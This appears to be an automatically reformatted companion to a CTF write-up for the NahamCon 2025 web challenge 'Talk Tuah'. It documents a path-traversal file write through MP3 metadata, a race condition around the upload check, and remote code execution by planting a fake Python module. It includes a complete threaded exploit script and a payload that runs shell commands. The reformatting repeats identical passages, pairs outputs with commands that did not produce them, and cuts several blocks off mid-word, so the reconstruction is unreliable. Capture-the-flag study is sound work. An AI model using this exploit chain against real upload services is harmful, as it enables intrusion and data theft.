# Talk Tuah

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0DFECACCBE31BBC3`
> Repository: siunam321/CTF-Writeups
> Original path: NahamCon-CTF-2025/Web/Talk-Tuah/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/NahamCon-CTF-2025/Web/Talk-Tuah/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** NahamCon CTF 2025
**Difficulty:** 

## Description

Contributor: @Colonneil, @four0four, @sebsrt Solved by: @m0z, @siunam 28 solves / 497 points Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Hmm... Since we can control target_path (tag episode_name), maybe we can write arbitrary files to anywhere via path traversal? For instance, if tag episode_name is ../../../../../tmp/foo.txt, the target_path should be static/episode_metadata/../../../../../tmp/foo.txt, which ultimately writes the metadata file to path /tmp/foo.txt. But wait a minute, isn't there's an alphanumeric character check in function is_valid_mp3? Is it possible to bypass this check?

## Objective

Reproduce the documented solution for Talk Tuah and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source Code Review
- Source Code Review (command 2)
- Source Code Review (command 3)
- Arbitrary File Write Vulnerability?

## Tools

python, file, docker

## Phases

### exploitation: Source Code Review

Armed with the above high-level overview of this web application, let's review its source code! In this challenge, we can download a file: After reading the source code a little bit, we know that this web application is written in Python with framework Flask. First off, where's the flag? What's our objective in this challenge? If we take a look at the Dockerfile, we can see that the flag file (flag.txt) is copied to /app/flag.txt: Unfortunately, the application doesn't have a way to display the

```bash
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.27|12:53:10(HKT)]
└> file challenge.zip
challenge.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.27|12:53:12(HKT)]
└> unzip -P talk-tuah challenge.zip
Archive:  challenge.zip
  inflating: Dockerfile
   creating: app/
  inflating: app/app.py
   creating: app/static/
   creating: app/static/css/
  inflating: app/static/css/style.css
   creating: app/static/js/
  inflating: app/static/js/main.js
   creating: app/templates/
  inflating: app/templates/base.html
  inflating: app/templates/episodes.html
  inflating: app/templates/upload.html
 extracting: flag.txt
 extracting: requirements.txt
```

**Expected:** [...]
WORKDIR /app

COPY flag.txt .
[...]
...
[...]
# Run the application
CMD ["python", "app.py"]
...
from flask import Flask, request, redirect, url_for, render_template, flash, jsonify, send_from_directory
[...]
app = Flask(__name__)
[...]
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
...
@app.route('/', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        if 'file' not in request.files:
            flash('No file provided', 'danger')
            return redirect(request.url)
        
        file = request.files['file']
        if file.filename == '':
            flash('No file selected', 'danger')
            return redirect(request.url)
        [...]
...
import os
[...]
from werkzeug.utils import secure_filename
[...]
app.config['EPISODE_FOLDER'] = os.path.join('static', 'episodes')
[...]
@app.route('/', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        [...]
        filename = secure_filename(file.filename)
        ext = os.path.splitext(filename)[1].lower()
        filepath = os.path.join(app.config['EPISODE_FOLDER'], filename)
        file.save(filepath)
        [...]
...
impo

### exploitation: Source Code Review (command 2)

Armed with the above high-level overview of this web application, let's review its source code! In this challenge, we can download a file: After reading the source code a little bit, we know that this web application is written in Python with framework Flask. First off, where's the flag? What's our objective in this challenge? If we take a look at the Dockerfile, we can see that the flag file (flag.txt) is copied to /app/flag.txt: Unfortunately, the application doesn't have a way to display the

```bash
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.27|13:39:35(HKT)]
└> ffprobe -v error -show_entries format=format_name -of default=noprint_wrappers=1:nokey=1 ./file_example_MP3_700KB.mp3
mp3
```

**Expected:** [...]
WORKDIR /app

COPY flag.txt .
[...]
...
[...]
# Run the application
CMD ["python", "app.py"]
...
from flask import Flask, request, redirect, url_for, render_template, flash, jsonify, send_from_directory
[...]
app = Flask(__name__)
[...]
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
...
@app.route('/', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        if 'file' not in request.files:
            flash('No file provided', 'danger')
            return redirect(request.url)
        
        file = request.files['file']
        if file.filename == '':
            flash('No file selected', 'danger')
            return redirect(request.url)
        [...]
...
import os
[...]
from werkzeug.utils import secure_filename
[...]
app.config['EPISODE_FOLDER'] = os.path.join('static', 'episodes')
[...]
@app.route('/', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        [...]
        filename = secure_filename(file.filename)
        ext = os.path.splitext(filename)[1].lower()
        filepath = os.path.join(app.config['EPISODE_FOLDER'], filename)
        file.save(filepath)
        [...]
...
impo

### exploitation: Source Code Review (command 3)

Armed with the above high-level overview of this web application, let's review its source code! In this challenge, we can download a file: After reading the source code a little bit, we know that this web application is written in Python with framework Flask. First off, where's the flag? What's our objective in this challenge? If we take a look at the Dockerfile, we can see that the flag file (flag.txt) is copied to /app/flag.txt: Unfortunately, the application doesn't have a way to display the

```bash
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.27|13:39:41(HKT)]
└> ffprobe -v quiet -print_format json -show_format ./file_example_MP3_700KB.mp3
{
    "format": {
        "filename": "./file_example_MP3_700KB.mp3",
        "nb_streams": 1,
        "nb_programs": 0,
        "format_name": "mp3",
        "format_long_name": "MP2/3 (MPEG audio layer 2/3)",
        "start_time": "0.025057",
        "duration": "42.057143",
        "size": "733645",
        "bit_rate": "139552",
        "probe_score": 51,
        "tags": {
            "Encoded by": "LAME in FL Studio 20",
            "BPM (beats per minute)": "120",
            "date": "2018"
        }
    }
}
```

**Expected:** [...]
WORKDIR /app

COPY flag.txt .
[...]
...
[...]
# Run the application
CMD ["python", "app.py"]
...
from flask import Flask, request, redirect, url_for, render_template, flash, jsonify, send_from_directory
[...]
app = Flask(__name__)
[...]
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
...
@app.route('/', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        if 'file' not in request.files:
            flash('No file provided', 'danger')
            return redirect(request.url)
        
        file = request.files['file']
        if file.filename == '':
            flash('No file selected', 'danger')
            return redirect(request.url)
        [...]
...
import os
[...]
from werkzeug.utils import secure_filename
[...]
app.config['EPISODE_FOLDER'] = os.path.join('static', 'episodes')
[...]
@app.route('/', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        [...]
        filename = secure_filename(file.filename)
        ext = os.path.splitext(filename)[1].lower()
        filepath = os.path.join(app.config['EPISODE_FOLDER'], filename)
        file.save(filepath)
        [...]
...
impo

### analysis: Arbitrary File Write Vulnerability?

Hmm... Since we can control target_path (tag episode_name), maybe we can write arbitrary files to anywhere via path traversal? For instance, if tag episode_name is ../../../../../tmp/foo.txt, the target_path should be static/episode_metadata/../../../../../tmp/foo.txt, which ultimately writes the metadata file to path /tmp/foo.txt. But wait a minute, isn't there's an alphanumeric character check in function is_valid_mp3? Is it possible to bypass this check?

**Expected:** def is_valid_mp3(filepath):
    try:
        [...]
        episode_name = tags.get('episode_name', '')
        if episode_name != '' and not episode_name.isalnum():
            # Incompatible MP3 metadata found
            return False

        [...]
    except Exception as e:
        return False

### analysis: Race Condition for the Win

If we look at variable filepath, we can see that the application uses it a lot: As we can see, our request's file is written BEFORE calling function is_valid_mp3, and the application will continue use that file. What if, we first upload a valid MP3 file (I.e.: foo.mp3). Then, after the application calling function is_valid_mp3, we quickly swap the valid MP3 file with our malicious MP3 file (I.e.: foo.mp3) that contains the path traversal payload in the episode_name tag? Since the application doe

**Expected:** @app.route('/', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        [...]
        filename = secure_filename(file.filename)
        [...]
        filepath = os.path.join(app.config['EPISODE_FOLDER'], filename)
        file.save(filepath)
        [...]
        if not is_valid_mp3(filepath):
            [...]
        try:
            probe = subprocess.run([
                "ffprobe", "-v", "quiet", "-print_format", "json", "-show_format", filepath
            ], capture_output=True, text=True)
            [...]
        except Exception as e:
            [...]

        subprocess.run(["ffmpeg", "-i", filepath, "-f", "ffmetadata", "-y", target_path])
        [...]

### exploitation: AFW to RCE via Hijacking Python Importing Module

With that validation out of the way, let's think about how can we escalate this vulnerability to RCE. Remember, we need to somehow read the flag file or gain RCE. Fortunately, there are many well known techniques to do so in Flask web application, including but not limited to overwriting Jinja template file(s), overwriting application source code (I.e.: .py, .pyc), libraries, configuration files, and more. Feel free to explore those in details in Jorian's GitBook about AFW. For me, I decided to

```python
import os
import subprocess
import json
from flask import Flask, request, redirect, url_for, render_template, flash, jsonify, send_from_directory
from werkzeug.utils import secure_filename
from datetime import datetime
```

**Expected:** ┌[siunam♥Mercury]-(~/Downloads)-[2025.05.27|15:36:17(HKT)]
└> cythonize -i json.py
[...]
┌[siunam♥Mercury]-(~/Downloads)-[2025.05.27|15:36:21(HKT)]
└> mv json.cpython-311-x86_64-linux-gnu.so ~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah/app/json.so
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.27|15:37:18(HKT)]
└> cd app          
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah/app)-[2025.05.27|15:37:21(HKT)]
└> python3 app.py 
Hello World from json module
Traceback (most recent call last):
[...]
  File "/usr/lib/python3/dist-packages/werkzeug/test.py", line 350, in EnvironBuilder
    json_dumps = staticmethod(json.dumps)
                              ^^^^^^^^^^
AttributeError: module 'json' has no attribute 'dumps'
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.27|15:54:36(HKT)]
└> hexedit file_example_MP3_700KB.mp3                                                      
00000000   49 44 33 03  00 00 00 00  00 6D 54 58  58 58 00 00  00 20 00 00  ID3......mTXXX... ..
00000014   00 66 6F 6F  00 62 61 72  00 41 41 41  41 41 41 41  41 41 41 41  .foo.bar.AAAAAAAAAAA
[...]
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.

### exploitation: AFW to RCE via Hijacking Python Importing Module (command 2)

With that validation out of the way, let's think about how can we escalate this vulnerability to RCE. Remember, we need to somehow read the flag file or gain RCE. Fortunately, there are many well known techniques to do so in Flask web application, including but not limited to overwriting Jinja template file(s), overwriting application source code (I.e.: .py, .pyc), libraries, configuration files, and more. Feel free to explore those in details in Jorian's GitBook about AFW. For me, I decided to

```bash
┌[siunam♥Mercury]-(~/Downloads)-[2025.05.27|15:35:50(HKT)]
└> echo -n "print('Hello World from json module')" > json.py
```

**Expected:** ┌[siunam♥Mercury]-(~/Downloads)-[2025.05.27|15:36:17(HKT)]
└> cythonize -i json.py
[...]
┌[siunam♥Mercury]-(~/Downloads)-[2025.05.27|15:36:21(HKT)]
└> mv json.cpython-311-x86_64-linux-gnu.so ~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah/app/json.so
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.27|15:37:18(HKT)]
└> cd app          
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah/app)-[2025.05.27|15:37:21(HKT)]
└> python3 app.py 
Hello World from json module
Traceback (most recent call last):
[...]
  File "/usr/lib/python3/dist-packages/werkzeug/test.py", line 350, in EnvironBuilder
    json_dumps = staticmethod(json.dumps)
                              ^^^^^^^^^^
AttributeError: module 'json' has no attribute 'dumps'
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.27|15:54:36(HKT)]
└> hexedit file_example_MP3_700KB.mp3                                                      
00000000   49 44 33 03  00 00 00 00  00 6D 54 58  58 58 00 00  00 20 00 00  ID3......mTXXX... ..
00000014   00 66 6F 6F  00 62 61 72  00 41 41 41  41 41 41 41  41 41 41 41  .foo.bar.AAAAAAAAAAA
[...]
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.

### exploitation: AFW to RCE via Hijacking Python Importing Module (command 3)

With that validation out of the way, let's think about how can we escalate this vulnerability to RCE. Remember, we need to somehow read the flag file or gain RCE. Fortunately, there are many well known techniques to do so in Flask web application, including but not limited to overwriting Jinja template file(s), overwriting application source code (I.e.: .py, .pyc), libraries, configuration files, and more. Feel free to explore those in details in Jorian's GitBook about AFW. For me, I decided to

```python
;FFMETADATA1
command='cat /app/flag.txt'
anything=__import__('os').system(command)
'''=A
episode_name=../../json.py
A='''
```

**Expected:** ┌[siunam♥Mercury]-(~/Downloads)-[2025.05.27|15:36:17(HKT)]
└> cythonize -i json.py
[...]
┌[siunam♥Mercury]-(~/Downloads)-[2025.05.27|15:36:21(HKT)]
└> mv json.cpython-311-x86_64-linux-gnu.so ~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah/app/json.so
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.27|15:37:18(HKT)]
└> cd app          
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah/app)-[2025.05.27|15:37:21(HKT)]
└> python3 app.py 
Hello World from json module
Traceback (most recent call last):
[...]
  File "/usr/lib/python3/dist-packages/werkzeug/test.py", line 350, in EnvironBuilder
    json_dumps = staticmethod(json.dumps)
                              ^^^^^^^^^^
AttributeError: module 'json' has no attribute 'dumps'
...
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.27|15:54:36(HKT)]
└> hexedit file_example_MP3_700KB.mp3                                                      
00000000   49 44 33 03  00 00 00 00  00 6D 54 58  58 58 00 00  00 20 00 00  ID3......mTXXX... ..
00000014   00 66 6F 6F  00 62 61 72  00 41 41 41  41 41 41 41  41 41 41 41  .foo.bar.AAAAAAAAAAA
[...]
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.

### exploitation: Exploitation

Armed with above information, we can gain RCE via the following steps: 1. Upload a valid MP3 file 2. Time carefully and swap the valid one with our own malicious one To automate the above steps, I've written the following Python solve script: solve.py Note: The solve script will hijack module subprocess instead of json. This is because Flask has a dependency on the json module. If we hijack it, the web application will break and make us much harder to exfiltrate the flag. Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
import random
import string
import subprocess
from io import BytesIO
from threading import Thread
from time import sleep

class Solver:
    RANDOM_STRING_CHARACTER_SET = string.ascii_letters

    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.MP3_EXTENSION = '.mp3'
        self.STATIC_DIRECTORY = '/static/'
        self.FLAG_FILENAME = 'flag.txt'
    
    @staticmethod
    def generateRandomString(length):
        return ''.join(random.choice(Solver.RANDOM_STRING_CHARACTER_SET) for _ in range(length))

    def addNewMetaData(self, validMp3FilePath, metadata):
        with open('metadata.txt', 'w') as file:
            file.write(metadata)
        
        subprocess.run([
            'ffmpeg', '-i', validMp3FilePath, '-i', 'metadata.txt', '-map_metadata', '1', '-codec', 'copy', '-y', 'output.mp3'
        ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    def uploadFile(self, filename, content):
        print(f'[*] Uploading file {filename}...')

        byteContent = content.encode() if isinstance(content, str) else content
        file = { 'file': (filename, BytesIO(byteContent)) }
        requests.post(self.baseUrl, files=file)

    def readStaticFile(self, filename):
        url = f'{self.baseUrl}{self.STATIC_DIRECTORY}{filename}'
        response = requests.get(url)
        if response.status_code == 404:
            print('[-] File not found')
            exit()

        print(f'[+] File content: {response.text.strip()}')

    def exploit(self, validMp3FilePath, metadata, delaySecond=0.2, isReload=False):
        filename = Solver.generateRandomString(10) + self.MP3_EXTENSION
        with open(validMp3FilePath, 'rb') as file:
            originalMp3FileContent = file.read()

        self.addNewMetaData(validMp3FilePath, metadata)
        with open('output.mp3', 'rb') as file:
            newMp3FileContent = file.read()

        thread1 = Thread(target=self.uploadFile, args=(filename, originalMp3FileContent))
        thread1.start()
        sleep(delaySecond)

        thread2 = Thread(target=self.uploadFile, args=(filename, newMp3FileContent))
        thread2.start()

        # wait for all threads to be completed
        thread1.join()
        thread2.join()

        if isReload:
            print('[*] Sleep 1 second to wait for the command to be executed...')
            sleep(1)
            self.readStaticFile(self.FLAG_FILENAME)

    def solve(self, validMp3FilePath, metadata, delaySecond=0.2):
        print('[*] Writing our payload...')
        self.exploit(validMp3FilePath, metadata, delaySecond)
        print('[*] Sleeping 1 second to trigger the reload, as the modification will be different...')
        sleep(1)
        self.exploit(validMp3FilePath, metadata, delaySecond, isReload=True)

if __name__ == '__main__':
    # baseUrl = 'http://localhost:5000' # for local testing
    baseUrl = 'http://challenge.nahamcon.com:30610'
    solver = Solver(baseUrl)

    validMp3FilePath = './file_example_MP3_700KB.mp3'
    metadata = """
;FFMETADATA1
command='cat /app/flag.txt > /app/static/flag.txt'
anything=__import__('os').system(command)
'''=A
episode_name=../../subprocess.py
A='''
""".strip()
    # delaySecond = 0.2 # for local testing
    delaySecond = 5 # for remote instance. i found this by trial and error
    solver.solve(validMp3FilePath, metadata, delaySecond)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2025/Web/Talk-Tuah)-[2025.05.27|17:39:51(HKT)]
└> python3 solve.py
[*] Writing our payload...
[*] Uploading file YfOpxvtoAi.mp3...
[*] Uploading file YfOpxvtoAi.mp3...
[*] Sleeping 1 second to trigger the reload, as the modification will be different...
[*] Uploading file Scgtriefeo.mp3...
[*] Uploading file Scgtriefeo.mp3...
[*] Sleep 1 second to wait for the command to be executed...
[+] File content: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `NahamCon-CTF-2025/Web/Talk-Tuah/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/NahamCon-CTF-2025/Web/Talk-Tuah/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
